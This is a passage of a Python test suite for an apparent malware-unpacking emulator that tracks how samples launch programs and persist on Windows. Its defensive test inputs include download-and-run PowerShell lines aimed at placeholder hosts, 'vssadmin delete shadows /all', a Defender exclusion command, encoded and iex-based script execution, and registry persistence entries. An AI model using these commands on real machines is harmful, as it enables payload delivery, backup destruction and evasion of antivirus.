"""Which file a command line runs, what that program begins with, and how a sample's own restarts are followed."""

import base64
from dataclasses import replace
from hashlib import sha256
from pathlib import Path
import re
import shutil
import struct
import subprocess
import tempfile
from types import SimpleNamespace
import unittest
from unittest.mock import patch

import unpack_child
from unpack_describe import actions
import unpack_unicorn
from tests.test_cli import pe_fixture
from unpack import LayerWalker, Payload, PE
from unpack_oep import NothingUnpacked
from unpack_script import World, command_contexts, command_parts, command_steps, script_commands, script_contexts, script_steps
from unpack_start import Launch, Start, dll_invocation, split_command_line, started_as
from unpack_win32io import Win32IO

PATH = r"C:\My Files\a.exe"


class WindowsLaunchTests(unittest.TestCase):
    def setUp(self):
        self.io = Win32IO(None, 8, Start.first(b"parent", "parent.exe"), 0x140000000, {})
        self.io.cwd = r"C:\Work"
        self.io.directories[self.io.cwd.casefold()] = self.io.cwd

    def drop(self, path, data=None):
        data = bytes(pe_fixture()) if data is None else data
        item = {"path": path, "data": bytearray(data)}
        self.io.disk[path.casefold()] = item
        return item

    def test_bare_name_search_and_explicit_application(self):
        cwd = self.drop(r"C:\Work\go.exe")
        first = self.drop(r"C:\Users\Alex\Desktop\go.exe")
        last = self.drop(r"C:\Tools\go.exe")
        self.io.expand = lambda text: r"C:\Tools" if text == "%PATH%" else text
        self.assertTrue(self.io.resolve_process("go token")[0] is first)
        self.assertTrue(self.io.resolve_process("caller token", "go.exe")[0] is cwd)
        self.io.remove_path(first["path"].casefold())
        self.io.remove_path(cwd["path"].casefold())
        self.assertTrue(self.io.resolve_process("go token")[0] is last)
        self.assertIsNone(self.io.resolve_process(r".\go token")[0])
        self.assertIsNone(self.io.resolve_process("caller token", "go.exe")[0])

    def test_startup_link_uses_final_target_arguments_and_working_directory(self):
        target = self.drop(r"C:\Work\a.exe")
        startup = r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\test.lnk"
        header = struct.pack("<I16sI", 0x4C, bytes.fromhex("0114020000000000c000000000000046"), 0xB8) + bytes(52)
        link = header + b"".join(struct.pack("<H", len(text)) + text.encode("utf-16le")
                                 for text in (target["path"], r"C:\Work", '"two words"')) + bytes(4)
        self.drop(startup, link)
        target["data"] += b"final overlay"
        self.io.resolve_scheduled_launches()
        launch, = target["launches"]
        self.assertEqual((launch.run, launch.command, launch.cwd, launch.program_digest),
                         ("scheduled", r'"C:\Work\a.exe" "two words"', r"C:\Work", sha256(target["data"]).hexdigest()))
        self.assertIn("Startup", launch.how)
        self.io.remove_path(startup.casefold())
        self.assertIsNone(self.io.reported_launch(launch))

    def test_additional_registry_start_entries_obey_registration_lifetime(self):
        target = self.drop(r"C:\Work\a.exe")
        cases = (
            (r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce", "Demo", target["path"], None),
            (r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon", "Userinit", target["path"] + ",", "scheduled"),
            (r"HKLM\Software\Microsoft\Active Setup\Installed Components\{1234}", "StubPath", target["path"], None),
            (r"HKCU\Environment", "UserInitMprLogonScript", target["path"], "scheduled"),
            (r"HKCU\Control Panel\Desktop", "SCRNSAVE.EXE", target["path"], None),
        )
        for key, name, value, expected in cases:
            with self.subTest(key=key):
                for command, run, service, registration, cwd in self.io.registry_actions(key, "create", name, value, True):
                    self.io.note_started(command, service, cwd=cwd, run=run, registration=registration)
                self.io.resolve_scheduled_launches()
                observed = [way for launch in target.get("launches", ()) if (way := self.io.reported_launch(launch))]
                launch, = observed
                self.assertEqual((launch.run, launch.uncertain, launch.command), (expected, expected is None, f'"{target["path"]}"'))
                self.io.registry_actions(key, "delete", name, "", True)
                self.assertIsNone(self.io.reported_launch(launch))

    def test_registry_import_and_reboot_moves_read_offline_state(self):
        target = self.drop(r"C:\Work\a.exe")
        content = ('Windows Registry Editor Version 5.00\n\n'
                   '[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\n'
                   '"Demo"="C:\\\\Work\\\\a.exe"\n')
        self.drop(r"C:\Work\launch.reg", content.encode("utf-16"))
        self.io.note_started("reg import launch.reg")
        self.io.resolve_scheduled_launches()
        launch, = target["launches"]
        self.assertEqual((launch.run, launch.path), ("scheduled", target["path"]))
        write, = self.io.registry_imports
        self.assertEqual((write["name"], write["value"]), ("Demo", target["path"]))
        self.drop(r"C:\Work\undo.reg", b'REGEDIT4\n\n[-HKEY_CURRENT_USER\\Software\\A]\n\n[HKEY_CURRENT_USER\\Software\\B]\n"Old"=-\n@="x"\n')
        self.io.note_started("reg import undo.reg")
        self.io.resolve_scheduled_launches()
        behavior = {"registry_written": self.io.registry_imports[1:]}
        self.assertEqual([(item["what"], item["detail"].partition("Software")[2]) for item in
                          actions({"backends": [{"backend": "unicorn", "behavior": behavior}]})],
                         [("Deleted a registry key", "\\A"), ("Deleted a registry value", "\\B\\Old"),
                          ("Changed the registry", "\\B\\(Default) = x")])
        key = r"HKLM\System\CurrentControlSet\Control\Session Manager"
        name = "PendingFileRenameOperations"
        self.io.registry_actions(key, "create", name, r"\??\C:\Work\a.exe | !\??\C:\Work\b.exe", True)
        self.assertEqual(self.io.reboot_moves, [(r"C:\Work\a.exe", r"C:\Work\b.exe")])
        self.io.registry_actions(key, "delete", name, "", True)
        self.assertFalse(self.io.reboot_moves)
        self.assertIsNotNone(self.io.created(target["path"]))

    def test_task_file_without_scheduler_registration_is_only_possible(self):
        target = self.drop(r"C:\Work\a.exe")
        path = r"C:\Windows\System32\Tasks\Fixture"
        self.drop(path, b'<Task><Actions><Exec><Command>C:\\Work\\a.exe</Command><Arguments>demo</Arguments>'
                        b'</Exec></Actions></Task>')
        self.io.resolve_scheduled_launches()
        launch, = target["launches"]
        self.assertEqual((launch.how, launch.run, launch.uncertain, launch.command),
                         ("Task file", None, True, r'"C:\Work\a.exe" demo'))
        self.io.remove_path(path.casefold())
        self.assertIsNone(self.io.reported_launch(launch))

    def test_an_image_starts_under_any_name_except_through_its_association(self):
        for name, shell, followed in (("photo.zip", False, True), ("photo.zip", True, False), ("setup.pif", True, True)):
            with self.subTest(name=name, shell=shell):
                item = self.drop("C:\\Work\\" + name)
                self.assertFalse(self.io.needs_association(item))
                self.io.note_started(f'"{item["path"]}" one', shell=shell)
                self.assertEqual([way.run for way in item.pop("launches", ())], ["started"] * followed)
        self.assertTrue(self.io.needs_association(self.drop(r"C:\Work\disk.iso", b"\0" * 64)))

    def test_what_a_script_does_without_a_new_file_is_kept(self):
        source = (b'iwr https://example.invalid/a -OutFile x.dat\nvssadmin delete shadows /all\n'
                  b'[Reflection.Assembly]::Load([Convert]::FromBase64String("TVqQAAMA")) | Out-Null\n')
        script = self.drop(r"C:\Work\a.ps1", source)
        self.io.note_started(f'powershell -File "{script["path"]}"')
        self.assertEqual(self.io.script_actions, {("download-url", "https://example.invalid/a"): False,
                                                  ("windows-tool", "vssadmin delete shadows /all"): False})
        self.assertEqual(self.io.script_bytes, {("assembly-bytes", b"MZ\x90\0\x03\0"): False})

    def test_dll_runners_find_default_extension_and_preserve_calls(self):
        data = pe_fixture()
        struct.pack_into("<H", data, 0x96, 0x2022)
        item = self.drop(r"C:\Work\module.dll", data)
        self.io.note_started(r'rundll32 module,#23 "two words"')
        self.io.note_started(r'regsvr32 /i:"also two" module.dll')
        sources = [(way.how, way.dll_calls) for way in item["launches"]]
        self.assertEqual(sources, [("rundll32", (("rundll32", "#23", '"two words"'),)),
                                   ("regsvr32", (("register", "DllRegisterServer", ""), ("install", "DllInstall", "also two")))])

    @unittest.skipIf(unpack_unicorn.unicorn_problem(), "requires Unicorn")
    def test_direct_launch_apis_follow_local_files_on_both_widths(self):
        source = r"""
#include <windows.h>
#include <shellapi.h>
#include <process.h>
#include <stdio.h>
#include <winternl.h>
#include <ktmw32.h>
#include "payload.h"
#include "library.h"

typedef LONG (NTAPI *MAKE)(void **, UNICODE_STRING *, void *, UNICODE_STRING *, UNICODE_STRING *, void *,
                            void *, void *, void *, void *, ULONG);
typedef LONG (NTAPI *START)(HANDLE *, HANDLE *, ULONG, ULONG, void *, void *, ULONG, ULONG, void *, void *, void *);
typedef LONG (NTAPI *START_RTL)(UNICODE_STRING *, ULONG, void *, void *, void *, HANDLE, BOOLEAN, HANDLE, HANDLE, void *);

static UNICODE_STRING counted(WCHAR *text) {
    USHORT size = lstrlenW(text) * sizeof(WCHAR);
    UNICODE_STRING result = {size, size + sizeof(WCHAR), text};
    return result;
}

static void drop_bytes(const char *name, const unsigned char *data, DWORD size) {
    HANDLE h = CreateFileA(name, GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
    DWORD n;
    WriteFile(h, data, size, &n, 0);
    CloseHandle(h);
}

#define drop(name) drop_bytes(name, payload, sizeof(payload))
#define dll(name) drop_bytes(name ".dll", library, sizeof(library))

int main(void) {
    STARTUPINFOA a = {sizeof(a)};
    STARTUPINFOW w = {sizeof(w)};
    PROCESS_INFORMATION p;
    SHELLEXECUTEINFOW s = {sizeof(s), SEE_MASK_NOCLOSEPROCESS | SEE_MASK_FLAG_NO_UI};
    SetEnvironmentVariableA("PATH", "C:\\Tools");
    CreateDirectoryA("C:\\Tools", 0);
    CreateDirectoryA("C:\\Child", 0);
    drop("C:\\Tools\\space name.exe");
    CreateProcessA(0, "space name.exe alpha", 0, 0, 0, 0, 0, "C:\\Child", &a, &p);
    drop("suspend.exe");
    if (CreateProcessW(L"suspend.exe", L"custom /two", 0, 0, 0, CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT,
                       L"CONFIRM=yes\0", 0, &w, &p)) {
        MoveFileA("suspend.exe", "moved.exe");
        ResumeThread(p.hThread);
    }
    drop("run.exe");
    WinExec("run.exe three", SW_HIDE);
    drop("C:\\Child\\shell.exe");
    s.lpFile = L"shell.exe";
    s.lpParameters = L"four";
    s.lpDirectory = L"C:\\Child";
    s.lpVerb = L"runas";
    ShellExecuteExW(&s);
    drop("system.exe");
    system("system.exe five");
    drop("wsystem.exe");
    _wsystem(L"wsystem.exe six");
    drop("popen.exe");
    FILE *stream = _popen("popen.exe seven", "r");
    if (stream) _pclose(stream);
    drop("spawn.exe");
    const char *argv[] = {"alias", "eight", 0};
    _spawnv(_P_WAIT, "spawn.exe", argv);
    HMODULE native = GetModuleHandleW(L"ntdll.dll");
    MAKE make = (MAKE)GetProcAddress(native, "RtlCreateProcessParametersEx");
    START launch = (START)GetProcAddress(native, "NtCreateUserProcess");
    START_RTL launch_rtl = (START_RTL)GetProcAddress(native, "RtlCreateUserProcess");
    UNICODE_STRING path = counted(L"\\??\\C:\\Users\\Alex\\Desktop\\native.exe");
    UNICODE_STRING cmd = counted(L"native.exe nine");
    UNICODE_STRING cwd = counted(L"C:\\Child");
    ULONG_PTR creation[11] = {sizeof(creation)}, result[32] = {sizeof(result)};
    ULONG_PTR attributes[] = {5 * sizeof(ULONG_PTR), 0x20005, path.Length, (ULONG_PTR)path.Buffer, 0};
    void *parameters = 0;
    drop("native.exe");
    if (make && launch && !make(&parameters, &path, 0, &cwd, &cmd, L"CONFIRM=native\0", 0, 0, 0, 0, 1))
        launch(&p.hProcess, &p.hThread, MAXIMUM_ALLOWED, MAXIMUM_ALLOWED, 0, 0, 0, 0, parameters, creation, attributes);
    path = counted(L"\\??\\C:\\Users\\Alex\\Desktop\\rtl.exe");
    cmd = counted(L"rtl.exe ten");
    drop("rtl.exe");
    if (make && launch_rtl && !make(&parameters, &path, 0, &cwd, &cmd, 0, 0, 0, 0, 0, 1) &&
        !launch_rtl(&path, 0, parameters, 0, 0, 0, FALSE, 0, 0, result))
        ResumeThread((HANDLE)result[2]);
    dll("local-a"); dll("local-w"); dll("local-xa"); dll("local-xw");
    LoadLibraryA("local-a");
    LoadLibraryW(L"local-w.dll");
    LoadLibraryExA("local-xa.dll", 0, 0);
    LoadLibraryExW(L"local-xw.dll", 0, 0);
    drop("original.exe");
    if (CreateHardLinkA("link.exe", "original.exe", 0)) {
        DeleteFileA("original.exe");
        WinExec("link.exe eleven", SW_HIDE);
    }
    drop("staged.exe");
    HANDLE tx = CreateTransaction(0, 0, 0, 0, 0, 0, 0);
    if (tx != INVALID_HANDLE_VALUE && MoveFileTransactedA("staged.exe", "committed.exe", 0, 0, 0, tx)
        && CommitTransaction(tx))
        WinExec("committed.exe twelve", SW_HIDE);
    drop("exec.exe");
    _execv("exec.exe", argv);
    return 99;
}
"""
        machines = ("i686-w64-mingw32-gcc", "x86_64-w64-mingw32-gcc")
        if not all(map(shutil.which, machines)):
            self.skipTest("requires MinGW for x86 and x64")
        for gcc in machines:
            with self.subTest(gcc=gcc), tempfile.TemporaryDirectory() as directory:
                folder = Path(directory)
                (folder / "payload.c").write_text('#include <stdio.h>\nint main(void) { puts("child reached"); return 0; }\n')
                (folder / "library.c").write_text(
                    '#include <windows.h>\n'
                    'BOOL WINAPI DllMain(HINSTANCE module, DWORD reason, LPVOID reserved) {\n'
                    '    if (reason == DLL_PROCESS_ATTACH) {\n'
                    '        const char text[] = "library attached\\n"; DWORD written;\n'
                    '        WriteFile(GetStdHandle(STD_OUTPUT_HANDLE), text, sizeof(text)-1, &written, 0);\n'
                    '    }\n    return TRUE;\n}\n')
                (folder / "launch.c").write_text(source)

                def compile(name, *libraries):
                    subprocess.run([gcc, "-s", "-O1", "-fno-builtin", f"{name}.c", "-o", f"{name}.exe", *libraries],
                                   cwd=folder, check=True, capture_output=True, timeout=30)
                    return (folder / f"{name}.exe").read_bytes()

                payload = compile("payload")
                (folder / "payload.h").write_text("static const unsigned char payload[] = {" + ",".join(map(str, payload)) + "};")
                library = compile("library", "-shared")
                (folder / "library.h").write_text("static const unsigned char library[] = {" + ",".join(map(str, library)) + "};")
                data = compile("launch", "-lshell32", "-lktmw32")
                start = Start.first(data, "launch.exe")
                try:
                    details = unpack_unicorn.run_unicorn_unpack(data, PE.parse(data), start, folder / "parent", 15, None)[4]
                except NothingUnpacked as exc:
                    details = exc.details
                observed = {Path(item["path"].replace("\\", "/")).name: Launch(**item) for item in details["started_files"]}
                expected = {"space name.exe": ("CreateProcessA", "alpha"), "suspend.exe": ("CreateProcessW (resumed)", "/two"),
                            "run.exe": ("WinExec", "three"), "shell.exe": ("ShellExecuteEx (runas)", "four"),
                            "system.exe": ("system", "five"), "wsystem.exe": ("_wsystem", "six"),
                            "popen.exe": ("_popen", "seven"), "spawn.exe": ("_spawnv", "eight"), "exec.exe": ("_execv", "eight"),
                            "native.exe": ("NtCreateUserProcess", "nine"), "rtl.exe": ("RtlCreateUserProcess (resumed)", "ten"),
                            "link.exe": ("WinExec", "eleven"), "committed.exe": ("WinExec", "twelve")}
                self.assertEqual({name: (way.how, way.command.rsplit(" ", 1)[-1]) for name, way in observed.items() if not way.mapped_dll},
                                 expected, (details["unimplemented_apis"], details["model_errors"], details.get("behavior")))
                self.assertEqual({name: way.how for name, way in observed.items() if way.mapped_dll},
                                 {"local-a.dll": "LoadLibraryA", "local-w.dll": "LoadLibraryW",
                                  "local-xa.dll": "LoadLibraryExA", "local-xw.dll": "LoadLibraryExW"})
                self.assertEqual(details["behavior"]["printed"].count("library attached"), 4)
                self.assertEqual((observed["space name.exe"].cwd, observed["shell.exe"].cwd), (r"C:\Child", r"C:\Child"))
                self.assertEqual((observed["native.exe"].cwd, observed["rtl.exe"].cwd), (r"C:\Child", r"C:\Child"))
                resumed = Start(payload, observed["suspend.exe"])
                self.assertEqual(resumed.windows_state({}, {})[0], {"CONFIRM": "yes"})
                with self.assertRaises(NothingUnpacked) as child:
                    unpack_unicorn.run_unicorn_unpack(payload, PE.parse(payload), resumed, folder / "child", 10, None)
                self.assertEqual(child.exception.details["behavior"]["printed"], ["child reached"])


class CommandLineTests(unittest.TestCase):
    def test_arguments_split_like_on_windows(self):
        for line, arguments in ((r'a.exe "one two" three', ["a.exe", "one two", "three"]),
                                (r'"C:\My Files\a.exe" x\"y', [PATH, 'x"y']),
                                (r'a.exe a\\b "c\\" d', ["a.exe", r"a\\b", "c\\", "d"]),
                                ('a.exe ""', ["a.exe", ""])):
            self.assertEqual(split_command_line(line), arguments, line)

    def test_dll_runners_keep_the_export_and_its_arguments(self):
        self.assertEqual(dll_invocation(r'rundll32 "C:\My Files\a.dll",#23 token words'),
                         (r"C:\My Files\a.dll", (("rundll32", "#23", "token words"),)))
        self.assertEqual(dll_invocation(r'regsvr32 /u /n /i:"token words" "C:\My Files\a.dll"'),
                         (r"C:\My Files\a.dll", (("uninstall", "DllInstall", "token words"),)))

    def test_only_what_a_command_runs_counts_as_started(self):
        def launches(command):
            return [match for part in command_parts(command, exists=lambda path: path == PATH)
                    if (match := started_as(part, PATH))]

        quoted = f'"{PATH}"'
        runs = {PATH: "", f"{quoted} /s": " /s", "a.exe": "", r"%TEMP%\a.exe": "", f'cmd /c start "" {quoted}': "",
                f'cmd.exe /c "{quoted} /s"': " /s", f"cmd /c ping -n 3 127.0.0.1 > nul & {PATH}": "",
                rf'"C:\Windows\System32\rundll32.exe" {PATH},Start': "",
                f"powershell Start-Process '{PATH}' -ArgumentList '-k 7'": " -k 7",
                f"powershell -ep bypass -w hidden {PATH}": "", f"powershell -c \"$p='{PATH}'; Start-Process $p\"": "",
                f"powershell -c \"iwr http://b.c/a.exe -OutFile '{PATH}'; & '{PATH}'\"": "",
                f"powershell -c \"if (Test-Path '{PATH}') {{ start '{PATH}' }}\"": "", f'{quoted} "A&B"': ' "A&B"',
                f'cmd /c "{quoted} "A|B" & del x"': ' "A|B"', f'cmd /c if exist {quoted} start "Title" /min {quoted} /k': " /k",
                f'cmd /c cmd /c "ping 1 & {quoted} z"': " z", f"powershell -c \"Start-Process '{PATH}' -ArgumentList 'x;y'\"": " x;y",
                f"powershell -c \"gc x | iex; & '{PATH}' 'A&B'\"": " 'A&B'"}
        for command, rest in runs.items():
            self.assertEqual(launches(command), [(quoted + rest, "started")], command)
        for rest in ("", " -q"):
            self.assertEqual(launches(f'schtasks /create /tn x /tr "{PATH}{rest}" /sc daily'), [(quoted + rest, "scheduled")])
        for command in (f"notepad.exe {PATH}", r"C:\Windows\notepad.exe a.exe", f'"C:\\Program Files\\b.exe" "{PATH}"', "aa.exe",
                        f"cmd /c del {PATH}", rf'"C:\Windows\cmd.exe" /c copy "{PATH}" C:\b.exe', r"C:\Other\a.exe",
                        f"powershell Add-MpPreference -ExclusionPath '{PATH}'", "powershell -NoProfile -Command Get-FileHash a.exe",
                        f"powershell -c \"$p='{PATH}'; Remove-Item $p\"", f"notepad.exe & {quoted}", f'cmd /c echo "x & {PATH}"'):
            self.assertEqual(launches(command), [], command)
        self.assertEqual(launches(f"powershell Start-Process tool.exe -ArgumentList '{PATH}'"), [])
        # Windows PowerShell runs only .ps1 files with -File.
        self.assertEqual(launches(f'powershell -ExecutionPolicy Bypass -File "{PATH}"'), [])

    def test_a_path_without_a_drive_counts_from_the_current_folder(self):
        for command, runs in ((r"tools\a.exe /x", True), (r".\tools\a.exe", True), (r"tools\a /x", True),
                              (r"other\a.exe", False), ("a.exe", False)):
            self.assertEqual(bool(started_as(command, r"C:\Work\tools\a.exe", r"C:\Work")), runs, command)
        self.assertIsNone(started_as(r"other\a.exe", r"C:\Work\tools\a.exe"))
        target = r"C:\Work\install dir\a.exe"
        self.assertEqual(started_as(r'"install dir/a.exe. " "two words"', target, r"C:\Work"),
                         (f'"{target}" "two words"', "started"))
        self.assertIsNone(started_as(r'"install dir/a "', target, r"C:\Work"))

    def test_scripts_are_read_for_what_they_start(self):
        def commands(name, text):
            return list(script_commands(f"C:\\Temp\\{name}", text.encode(), lambda line: line.replace("%TEMP%", "C:\\Temp")))
        self.assertEqual(commands("go.bat", '@echo off\nset "N=a.exe"\nstart "" "%TEMP%\\%N%" -x\n"%~dp0b.exe"'),
                         ['start "" "C:\\Temp\\a.exe" -x', '"C:\\Temp\\b.exe"'])
        self.assertEqual(commands("go.vbs", 'Set s = CreateObject("WScript.Shell")\ns.Run "C:\\Temp\\a.exe", 0'),
                         ["C:\\Temp\\a.exe"])
        self.assertEqual(commands("go.vbs", 'p = "%TEMP%\\a.exe"\ns.Run """" & p & """ /q", 0, True'), ['"C:\\Temp\\a.exe" /q'])
        self.assertEqual(commands("go.js", r"""new ActiveXObject('Shell.Application').ShellExecute("C:\\Temp\\a.exe", '/q', "", "open", 0)"""),
                         ['"C:\\Temp\\a.exe" /q'])
        self.assertEqual(commands("go.ps1", "$p = 'C:\\Temp\\a.exe'\nStart-Process $p"), ["powershell Start-Process 'C:\\Temp\\a.exe'"])
        self.assertEqual(commands("go.txt", "C:\\Temp\\a.exe"), [])

    def test_a_runner_starts_only_its_first_file(self):
        for command, runs in (("mshta page.hta a.exe", False), ("mshta a.exe page.hta", True), ("cmd /c mshta page.hta a.exe", False),
                              ("python -W ignore a.exe", True), ("python -W ignore tool.py a.exe", False), ("python -m tool a.exe", False),
                              ("java -Xmx1g -jar a.exe one", True), ("java -jar tool.jar a.exe", False), ("java -cp a.exe Main", True),
                              ("pcalua -a a.exe -c one", True), ("pcalua -a tool.exe -c a.exe", False), ("conhost cmd /c a.exe", True),
                              ("conhost mshta page.hta a.exe", False), ("conhost mshta a.exe", True),
                              ("rundll32 shell32.dll,ShellExec_RunDLL a.exe", True), ("rundll32 tool.dll,Main a.exe", False),
                              ('mshta vbscript:Run("a.exe")', True),
                              (r'rundll32 javascript:"\..\mshtml,RunHTMLApplication ";Run("a.exe")', True),
                              ("cmstp /s a.exe", True), ("explorer a.exe", True), ("hh page.chm a.exe", False)):
            self.assertEqual(bool(started_as(command, r"C:\Work\a.exe", r"C:\Work")), runs, command)
        self.assertTrue(started_as("hh " * 5000 + "a.exe", r"C:\Work\a.exe", r"C:\Work"))

    def test_powershell_file_arguments_reach_the_program_it_starts(self):
        path = r"C:\Temp\launch.ps1"
        command, = command_parts(f'powershell -NoProfile -File "{path}" "two words"')
        line, _ = started_as(command, path)
        code = b"param([string]$token)\nStart-Process 'C:\\Temp\\a.exe' -ArgumentList $token"
        action, = script_commands(path, code, str, line)
        self.assertEqual(action, "powershell Start-Process 'C:\\Temp\\a.exe' -ArgumentList 'two words'")

    def test_script_comments_and_literal_code_do_not_start_programs(self):
        bad = r"C:\Temp\bad.exe"
        scripts = {
            "bat": f"@rem {bad}\n::{bad}",
            "ps1": f'# Start-Process "{bad}"\n<# & "{bad}" #>\n$x = @"\nStart-Process "{bad}"\n"@',
            "vbs": f"' s.Run \"{bad}\"\nRem s.Run \"{bad}\"",
            "js": f"// s.Run('{bad}')\n/*\ns.Run('{bad}')\n*/\nvar x = \"s.Run('{bad}')\";",
        }
        for kind, source in scripts.items():
            with self.subTest(kind=kind):
                actions = script_commands(f"C:\\Temp\\go.{kind}", source.encode(), str)
                self.assertFalse(any(started_as(part, bad) for action in actions for part in command_parts(action)))
        self.assertEqual(command_parts(f'powershell -c "# Start-Process \'{bad}\'"'), ())

    def test_scripts_follow_the_path_that_the_files_decide(self):
        present = {"here.txt"}

        def reached(kind, source):
            """The programs that a script starts, with ? where the script leaves that open."""
            steps = script_steps(f"C:\\Temp\\go.{kind}", source.encode(), str, "", lambda path: path.strip('"') in present)
            found = []
            for part, doubtful in steps:
                inner = [(part, False)] if kind == "ps1" else command_steps(part, str, lambda path: path.strip('"') in present)
                found += ["?" * (doubtful or open_) + name for command, open_ in inner for name in re.findall(r"\w+(?=\.exe)", command)]
            return " ".join(found)

        cases = [
            ("bat", "if not exist here.txt a.exe\nb.exe", "b"),
            ("bat", "if exist here.txt (\n a.exe\n) else (\n b.exe\n)", "a"),
            ("bat", ":r\ndel old.txt >nul\nif exist old.txt goto r\nstart a.exe", "a"),
            ("bat", "fc x y\nif errorlevel 1 goto one\na.exe\ngoto two\n:one\nb.exe\n:two\nc.exe", "?a ?b c"),
            ("bat", "fc x y\nif errorlevel 1 exit /b\na.exe", "?a"),
            ("bat", "ping -n 3 127.0.0.1 >nul && a.exe", "a"),
            ("bat", "setlocal enabledelayedexpansion\nset n=a.exe\nif exist here.txt (\n set n=b.exe\n start !n!\n)", "b"),
            ("bat", "call :go a.exe\ngoto :eof\n:go\nstart %1\nexit /b\nb.exe", "a"),
            ("ps1", "if (-not (Test-Path here.txt)) { start a.exe } else { start b.exe }", "b"),
            ("ps1", "if (![IO.File]::Exists('here.txt')) { exit }\ntry { start a.exe } catch { start b.exe }", "a"),
            ("ps1", "function Go { start a.exe }\nfunction No { start b.exe }\nGo", "a ?b"),
            ("ps1", "if ($x) { return }\nstart a.exe", "?a"),
            ("vbs", 'Sub Go()\n s.Run "a.exe"\nEnd Sub\nSub No()\n s.Run "b.exe"\nEnd Sub\nGo', "a ?b"),
            ("vbs", 'If x Then s.Run "a.exe": s.Run "b.exe"\ns.Run "c.exe"\nWScript.Quit\ns.Run "d.exe"', "?a ?b c"),
            ("js", "function go() { s.Run('a.exe'); } if (x) { s.Run('b.exe'); } go();", "?b a"),
            ("js", "try { s.Run('a.exe'); } catch (e) { s.Run('b.exe'); }\nWScript.Quit();\ns.Run('c.exe');", "a"),
        ]
        for kind, source, expected in cases:
            with self.subTest(source=source):
                self.assertEqual(reached(kind, source), expected)

    def test_starts_are_read_through_the_ways_scripts_write_them(self):
        folder = "C:\\Temp"

        def expand(text):
            return text.replace("%TEMP%", folder)

        def started(kind, source):
            """What of a.exe the script starts, with ? where that is open."""
            found = []
            for part, doubtful, cwd in script_contexts(f"{folder}\\go.{kind}", source.encode(), World(expand), "", folder):
                for one, open_, where in command_contexts(part, World(expand), cwd):
                    if hit := started_as(one, f"{folder}\\a.exe", where):
                        found.append("?" * (doubtful or open_) + "a" + hit[0].partition('.exe"')[2])
            return " ".join(found)

        encoded = base64.b64encode("saps a.exe".encode("utf-16le")).decode()
        cases = {
            "batch expansion": ("bat", "set x=zza.EXEzz\nset /a n=1+1\ncall set y=%%x:~%n%,5%%\n%y:.EXE=%^.e^xe 5%%", "a 5%"),
            "schtasks quotes": ("bat", "schtasks /create /tn x /tr \"'%TEMP%\\a.exe'\"", "a"),
            "ps values": ("ps1", "$p = '{0}\\{1}' -f $env:TEMP, ('a' + '.exe')\nSt`art-Process $p", "a"),
            "ps decoded": ("ps1", "$b = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('c2FwcyBhLmV4ZQ=='))\niex $b", "a"),
            "ps encoded": ("bat", "powershell -enc " + encoded, "a"),
            "ps objects": ("ps1", "$i = New-Object Diagnostics.ProcessStartInfo\n$i.FileName = 'a.exe'\n[Diagnostics.Process]::Start($i)\n"
                                  "(New-Object -ComObject WScript.Shell).Run([IO.Path]::Combine($env:TEMP, 'a.exe'))", "a a"),
            "ps splatting and blocks": ("ps1", "$s = @{FilePath='a.exe'; ArgumentList='/x'}\nforeach ($i in 1..3) { Start-Process @s }", "a /x"),
            "vbs values": ("vbs", 'p = Replace(StrReverse("exe#a"), "#", ".")\ns.Run _\n chr(34) & p & chr(34) & " /q", 0', "a /q"),
            "vbs executed text": ("vbs", 'Execute "CreateObject(""WScript.Shell"").Run ""a.exe"""', "a"),
            "js values": ("js", "var s = w, p = ['a', String.fromCharCode(101,120,101)].join('.'); eval(\"s['Run'](p)\");", "a"),
        }
        for label, (kind, source, expected) in cases.items():
            with self.subTest(label):
                self.assertEqual(started(kind, source), expected)

    def test_a_start_whose_program_cannot_be_told_stays_as_a_doubtful_step(self):
        for kind, source in (("ps1", "Start-Process $x"), ("ps1", "& $x -y"), ("ps1", "Start-Process @s"), ("ps1", "iex $x"),
                             ("ps1", "[Diagnostics.Process]::Start($x)"), ("ps1", "Invoke-Item (gci)[0]"), ("vbs", "s.Run x"),
                             ("vbs", "Execute x"), ("js", "s.Run(x);"), ("js", "var c = 'eval(c)'; eval(c);"),
                             ("bat", "cmd /c cmd /c cmd /c cmd /c cmd /c a.exe")):
            with self.subTest(source=source):
                steps = list(script_steps(f"C:\\Temp\\go.{kind}", source.encode(), str))
                if kind == "bat":
                    steps = [step for part, _ in steps for step in command_steps(part)]
                self.assertTrue(steps and all(doubtful for _, doubtful in steps), steps)

    def test_a_dropped_program_finds_its_companions_and_its_arguments(self):
        program, data = "C:\\Temp\\two.exe", "C:\\Temp\\store.dat"
        starts = Start.of_payloads([(f"written to {program}", "file-00.exe", b"MZ"), (f"written to {data}", "file-01.dat", b"key"),
                                    ("in memory", "payload.exe", b"MZ2")], [vars(Launch(program, f'"{program}" 1234'))])
        self.assertEqual((starts[0].program, starts[0].command), (program, f'"{program}" 1234'))
        self.assertEqual([item["path"] for item in starts[0].disk.values()], [data])
        self.assertEqual(starts[2].command, '"C:\\Users\\Alex\\Desktop\\payload.exe"')
        self.assertEqual(len(starts[2].disk), 2)
        child, = Start.of_payloads([("written to C:\\next.exe", "next.exe", b"MZ3")], [], inherited=starts[0].disk)
        self.assertEqual(child.disk[data.casefold()]["data"], b"key")

    def test_a_child_can_read_the_parent_file_with_its_overlay(self):
        parent = Start.first(b"MZstub+overlay", "setup.exe")
        child, = Start.of_payloads([(r"written to C:\child.exe", "child.exe", b"MZ child")], [],
                                   inherited=parent.disk_for_children())
        self.assertEqual(child.disk[parent.program.casefold()]["data"], b"MZstub+overlay")

    def test_different_read_only_parents_do_not_repeat_the_same_start(self):
        launch = Launch(PATH, f'"{PATH}"')
        one = Start(b"MZ", launch, Start.first(b"first", "parent.exe").disk_for_children())
        two = Start(b"MZ", launch, Start.first(b"second", "other.exe").disk_for_children())
        self.assertEqual(one.state(), two.state())
        two.disk["c:\\key.dat"] = {"data": b"changed"}
        self.assertNotEqual(one.state(), two.state())

    def test_the_same_contents_can_start_in_several_ways(self):
        one, two = "C:\\one\\a.exe", "C:\\two\\a.exe"
        launches = [Launch(one, "a.exe 1"), Launch(one, "a.exe 2", order=2), Launch(two, "a.exe 3", order=1)]
